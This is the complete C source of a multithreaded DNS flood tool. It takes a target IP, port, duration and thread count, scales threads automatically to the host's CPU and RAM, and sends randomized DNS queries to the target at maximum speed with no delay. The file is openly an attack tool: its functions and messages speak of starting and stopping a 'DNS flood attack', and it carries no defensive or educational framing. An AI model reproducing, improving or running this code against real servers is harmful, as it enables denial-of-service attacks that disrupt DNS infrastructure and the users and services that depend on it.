#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>
#include <sys/sysinfo.h>

#define MAX_PAYLOADS 100
#define PAYLOAD_SIZE 512  // Typical DNS packet size
#define MAX_AUTO_THREADS 1000

// Global variable to track if attack should stop
volatile sig_atomic_t stop_attack = 0;

void usage() {
    printf("Usage: %s ip port time [threads|auto]\n", "./dnsflood");
    printf("Example: %s 192.168.1.1 53 60 10\n", "./dnsflood");
    printf("Example: %s 192.168.1.1 53 60 auto\n", "./dnsflood");
    printf("Note: For DNS attacks, port should typically be 53\n");
    exit(1);
}

// Signal handler for graceful termination
void handle_signal(int sig) {
    stop_attack = 1;
    printf("\nSignal received. Stopping attack...\n");
}

// Function to get number of CPU cores
int get_cpu_cores() {
    return get_nprocs();
}

// Function to calculate optimal thread count based on system resources
int calculate_optimal_threads() {
    int cpu_cores = get_cpu_cores();
    struct sysinfo sys_info;
    
    if (sysinfo(&sys_info) != 0) {
        perror("sysinfo");
        return cpu_cores * 2;  // Default fallback
    }
    
    // Calculate based on available RAM (1 thread per 100MB free RAM)
    long free_ram_mb = (sys_info.freeram * sys_info.mem_unit) / (1024 * 1024);
    int ram_based_threads = free_ram_mb / 100;
    
    // Use the minimum of CPU-based and RAM-based thread calculation
    int optimal_threads = (cpu_cores * 4 < ram_based_threads) ? cpu_cores * 4 : ram_based_threads;
    
    // Apply reasonable limits
    if (optimal_threads < 2) optimal_threads = 2;
    if (optimal_threads > MAX_AUTO_THREADS) optimal_threads = MAX_AUTO_THREADS;
    
    return optimal_threads;
}

struct thread_data {
    char *ip;
    int port;
    int time;
    int thread_id;
};

// Generate random domain name for DNS query
void generate_random_domain(char *domain, int max_len) {
    const char *chars = "abcdefghijklmnopqrstuvwxyz0123456789-";
    int len = rand() % 10 + 5;  // 5-14 characters
    if (len > max_len - 6) len = max_len - 6;  // Leave room for TLD
    
    for (int i = 0; i < len; i++) {
        domain[i] = chars[rand() % strlen(chars)];
    }
    
    // Add a random TLD
    const char *tlds[] = {".com", ".net", ".org", ".io", ".xyz", ".info", ".test", ".local"};
    const char *tld = tlds[rand() % (sizeof(tlds)/sizeof(tlds[0]))];
    strcpy(domain + len, tld);
}

// Create DNS query payload
void create_dns_payload(unsigned char *payload, int *payload_len) {
    // DNS header (simplified)
    unsigned short id = rand() % 65535;
    unsigned short flags = 0x0100;  // Standard query
    unsigned short qdcount = 0x0001;  // One question
    unsigned short ancount = 0x0000;
    unsigned short nscount = 0x0000;
    unsigned short arcount = 0x0000;
    
    // Copy header to payload
    memcpy(payload, &id, 2);
    memcpy(payload + 2, &flags, 2);
    memcpy(payload + 4, &qdcount, 2);
    memcpy(payload + 6, &ancount, 2);
    memcpy(payload + 8, &nscount, 2);
    memcpy(payload + 10, &arcount, 2);
    
    // Generate random domain for query
    char domain[64];
    generate_random_domain(domain, sizeof(domain));
    
    // Build question section
    int offset = 12;
    char *part = strtok(domain, ".");
    while (part != NULL) {
        int part_len = strlen(part);
        payload[offset++] = part_len;
        memcpy(payload + offset, part, part_len);
        offset += part_len;
        part = strtok(NULL, ".");
    }
    payload[offset++] = 0;  // End of domain name
    
    // Query type and class (A record, IN class)
    unsigned short qtype = 0x0001;  // A record
    unsigned short qclass = 0x0001; // IN class
    
    memcpy(payload + offset, &qtype, 2);
    offset += 2;
    memcpy(payload + offset, &qclass, 2);
    offset += 2;
    
    *payload_len = offset;
}

void *attack(void *arg) {
    struct thread_data *data = (struct thread_data *)arg;
    int sock;
    struct sockaddr_in server_addr;
    time_t endtime;
    
    // Create DNS payloads
    unsigned char payloads[MAX_PAYLOADS][PAYLOAD_SIZE];
    int payload_lens[MAX_PAYLOADS];
    
    // Fill payloads with DNS queries
    for (int i = 0; i < MAX_PAYLOADS; i++) {
        create_dns_payload(payloads[i], &payload_lens[i]);
    }

    if ((sock = socket(AF_INET, SOCK_DGRAM, 0)) < 0) {
        perror("Socket creation failed");
        free(data);
        pthread_exit(NULL);
    }

    // Set socket options for maximum performance
    int opt = 1;
    int buf_size = 1024 * 1024;  // 1MB buffer
    
    if (setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &buf_size, sizeof(buf_size)) < 0) {
        perror("Setsockopt failed");
    }
    
    if (setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt)) < 0) {
        perror("Setsockopt failed");
    }

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(data->port);
    
    if (inet_pton(AF_INET, data->ip, &server_addr.sin_addr) <= 0) {
        perror("Invalid address");
        close(sock);
        free(data);
        pthread_exit(NULL);
    }

    endtime = time(NULL) + data->time;
    
    printf("Thread %d started DNS flood on %s:%d\n", 
           data->thread_id, data->ip, data->port);

    unsigned long long packet_count = 0;
    unsigned long long total_bytes = 0;
    
    while (time(NULL) <= endtime && !stop_attack) {
        for (int i = 0; i < MAX_PAYLOADS && !stop_attack; i++) {
            ssize_t sent = sendto(sock, payloads[i], payload_lens[i], 0,
                       (const struct sockaddr *)&server_addr, 
                       sizeof(server_addr));
            
            if (sent < 0) {
                // Continue despite errors
                continue;
            }
            
            packet_count++;
            total_bytes += sent;
        }
        
        // No delays - maximum speed
    }

    close(sock);
    printf("Thread %d finished. Sent %llu DNS packets (%llu MB).\n", 
           data->thread_id, packet_count, total_bytes / (1024 * 1024));
    free(data);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 5) {
        usage();
    }

    // Setup signal handling for graceful shutdown
    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);

    char *ip = argv[1];
    int port = atoi(argv[2]);
    int attack_time = atoi(argv[3]);
    char *threads_arg = argv[4];
    int threads;
    
    // Determine thread count (auto or manual)
    if (strcmp(threads_arg, "auto") == 0) {
        threads = calculate_optimal_threads();
        printf("Auto-detected optimal threads: %d\n", threads);
    } else {
        threads = atoi(threads_arg);
        if (threads <= 0 || threads > MAX_AUTO_THREADS) {
            printf("Error: Thread count must be between 1 and %d\n", MAX_AUTO_THREADS);
            exit(1);
        }
    }
    
    // Input validation
    if (port <= 0 || port > 65535) {
        printf("Error: Invalid port number\n");
        exit(1);
    }
    
    if (attack_time <= 0) {
        printf("Error: Attack time must be positive\n");
        exit(1);
    }

    // Display system information for auto mode
    if (strcmp(threads_arg, "auto") == 0) {
        printf("System Info: %d CPU cores, ", get_cpu_cores());
        
        struct sysinfo sys_info;
        if (sysinfo(&sys_info) == 0) {
            long free_ram_mb = (sys_info.freeram * sys_info.mem_unit) / (1024 * 1024);
            printf("%ld MB free RAM\n", free_ram_mb);
        } else {
            printf("Unknown RAM\n");
        }
    }

    // Seed random number generator for varied payloads
    srand(time(NULL));
    
    pthread_t *thread_ids = malloc(threads * sizeof(pthread_t));
    if (!thread_ids) {
        perror("Memory allocation failed");
        exit(1);
    }

    printf("Starting DNS flood on %s:%d for %d seconds with %d threads\n", 
           ip, port, attack_time, threads);
    printf("Payload size: up to %d bytes\n", PAYLOAD_SIZE);
    printf("Press Ctrl+C to stop\n");

    for (int i = 0; i < threads; i++) {
        struct thread_data *data = malloc(sizeof(struct thread_data));
        if (!data) {
            perror("Memory allocation failed");
            free(thread_ids);
            exit(1);
        }
        
        data->ip = ip;
        data->port = port;
        data->time = attack_time;
        data->thread_id = i + 1;

        if (pthread_create(&thread_ids[i], NULL, attack, (void *)data) != 0) {
            perror("Thread creation failed");
            free(data);
            continue;
        }
    }

    // Wait for all threads to complete
    for (int i = 0; i < threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    free(thread_ids);
    printf("DNS flood attack finished\n");
    return 0;
}